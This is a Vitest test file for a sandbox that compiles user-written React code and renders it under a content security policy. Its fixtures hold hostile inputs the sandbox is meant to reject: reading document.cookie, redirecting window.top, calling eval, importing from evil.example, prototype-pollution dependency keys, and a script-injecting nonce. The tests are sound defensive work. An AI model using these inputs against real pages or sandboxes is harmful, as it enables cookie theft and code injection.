import { describe, expect, it } from "vitest";
import {
  buildOpenSandboxImportMap,
  renderOpenSandboxFrameHtml,
  validateAndCompileOpenSandboxCode,
} from "@/design/sandbox/open-sandbox";
import { resolveDesignTokens } from "@/design/tokens";
import { designCommentTargetSchema } from "@/lib/schemas/design";

describe("Open Sandbox mode compilation, security & rendering", () => {
  it("compiles valid React TSX and renders an isolated CSP frame without unsafe-eval", () => {
    const tsx = `
      import React, { useState } from "react";
      import * as THREE from "three";
      export default function SceneDemo() {
        const [count, setCount] = useState(0);
        return (
          <main data-version={THREE.REVISION}>
            <h1>3D Interactive Studio</h1>
            <button type="button" onClick={() => setCount(c => c + 1)}>Klik {count}</button>
          </main>
        );
      }
    `;
    const compiled = validateAndCompileOpenSandboxCode(tsx);
    expect(compiled.ok).toBe(true);
    if (!compiled.ok) return;

    const tokens = resolveDesignTokens(null, null, "custom");
    const rendered = renderOpenSandboxFrameHtml({
      compiledJs: compiled.compiledJs,
      tokens,
      platform: "web",
      sandboxDependencies: { three: "0.170.0" },
    });

    expect(rendered.html).toContain('data-vk-sandbox-mode="open_sandbox"');
    expect(rendered.html).toContain('<div id="vk-sandbox-root"></div>');
    expect(rendered.html).toContain("https://esm.sh/three@0.170.0");
    expect(rendered.html).not.toContain("unsafe-eval");
    expect(rendered.html).toContain("script-src 'nonce-");
  });

  it("blocks dangerous globals, eval, and non-allowlisted external CDN imports", () => {
    expect(
      validateAndCompileOpenSandboxCode(
        'export default function Bad(){ const x = document.cookie; return <div>{x}</div>; }',
      ).ok,
    ).toBe(false);
    expect(
      validateAndCompileOpenSandboxCode(
        'export default function Bad(){ window.top.location = "/"; return <div />; }',
      ).ok,
    ).toBe(false);
    expect(
      validateAndCompileOpenSandboxCode(
        'export default function Bad(){ return <div>{eval("1+1")}</div>; }',
      ).ok,
    ).toBe(false);
    expect(
      validateAndCompileOpenSandboxCode(
        'import evil from "https://evil.example/mod.js"; export default function Bad(){ return <div>{String(evil)}</div>; }',
      ).ok,
    ).toBe(false);
  });

  it("builds safe import maps and validates sbN comment targets", () => {
    const map = buildOpenSandboxImportMap({
      three: "0.170.0",
      recharts: "2.15.0",
      "../bad": "1.0.0",
    });
    expect(map.imports.three).toBe("https://esm.sh/three@0.170.0");
    expect(map.imports.recharts).toContain("https://esm.sh/recharts@2.15.0?deps=react@19");
    expect(map.imports["../bad"]).toBeUndefined();

    expect(
      designCommentTargetSchema.safeParse({ vk_id: "sb12", tag: "section" }).success,
    ).toBe(true);
  });

  it("hardens Import Map react-dom/, validates nonce, blocks .. / __proto__ deps, escapes <!--, and ignores commented export default", () => {
    const map = buildOpenSandboxImportMap({
      three: "0.170.0",
      "foo..bar": "1.0.0",
      __proto__: "1.0.0",
      constructor: "1.0.0",
      recharts: "2.15.0",
    });
    expect(map.imports["react-dom/"]).toMatch(/^https:\/\/esm\.sh\/react-dom@[^/]+\/$/);
    expect(map.imports["react-dom/"]).not.toContain("?deps=");
    expect(map.imports["foo..bar"]).toBeUndefined();
    expect(Object.hasOwn(map.imports, "__proto__")).toBe(false);
    expect(Object.hasOwn(map.imports, "constructor")).toBe(false);

    const commentedTsx = `
      // export default function FakeInComment() { return null; }
      /* export default class AlsoFake {} */
      export default function RealComponent() {
        const htmlHint = "<!-- not closing script";
        return <div data-hint={htmlHint}>OK</div>;
      }
    `;
    const compiled = validateAndCompileOpenSandboxCode(commentedTsx);
    expect(compiled.ok).toBe(true);
    if (!compiled.ok) return;

    const tokens = resolveDesignTokens(null, null, "custom");
    const rendered = renderOpenSandboxFrameHtml({
      compiledJs: compiled.compiledJs,
      tokens,
      platform: "web",
      nonce: 'bad"<script>',
    });

    expect(rendered.nonce).not.toContain("<");
    expect(rendered.html).toContain(`'nonce-${rendered.nonce}'`);
    expect(rendered.html).toContain("<\\!-- not closing script");
    expect(rendered.html).toContain("const __VK_SANDBOX_APP__ = RealComponent;");
    expect(rendered.html).not.toContain("const __VK_SANDBOX_APP__ = FakeInComment;");
  });

  it("handles regex literals with quotes, nested template literals, export async/alias default, and motion/react deps", () => {
    const trickyTsx = [
      'import { motion } from "motion/react";',
      "const quoteRegex = /['\"]/;",
      "const nested = `a ${`it's`} b`;",
      "export async function loadHint() { return String(quoteRegex) + nested; }",
      "function Widget() { return <motion.div>{String(quoteRegex)}</motion.div>; }",
      "export { Widget as default };",
    ].join("\n");

    const compiled = validateAndCompileOpenSandboxCode(trickyTsx);
    expect(compiled.ok).toBe(true);
    if (!compiled.ok) return;

    const tokens = resolveDesignTokens(null, null, "custom");
    const rendered = renderOpenSandboxFrameHtml({
      compiledJs: compiled.compiledJs,
      tokens,
      platform: "web",
      sandboxDependencies: {
        motion: "12.0.0",
        react: "19.1.0",
        "bad-star": "*",
        "bad-latest": "latest",
      },
    });

    expect(rendered.html).toContain("const __VK_SANDBOX_APP__ = Widget;");
    expect(rendered.html).not.toMatch(/\bexport\s+async\s+function\b/);
    expect(rendered.html).toContain(
      "https://esm.sh/motion@12.0.0/react?deps=react@19.1.0,react-dom@19.1.0",
    );
    expect(rendered.html).toContain(
      "https://esm.sh/react-dom@19.1.0?deps=react@19.1.0",
    );
    expect(rendered.html).not.toContain("bad-star");
    expect(rendered.html).not.toContain("bad-latest");
  });
});
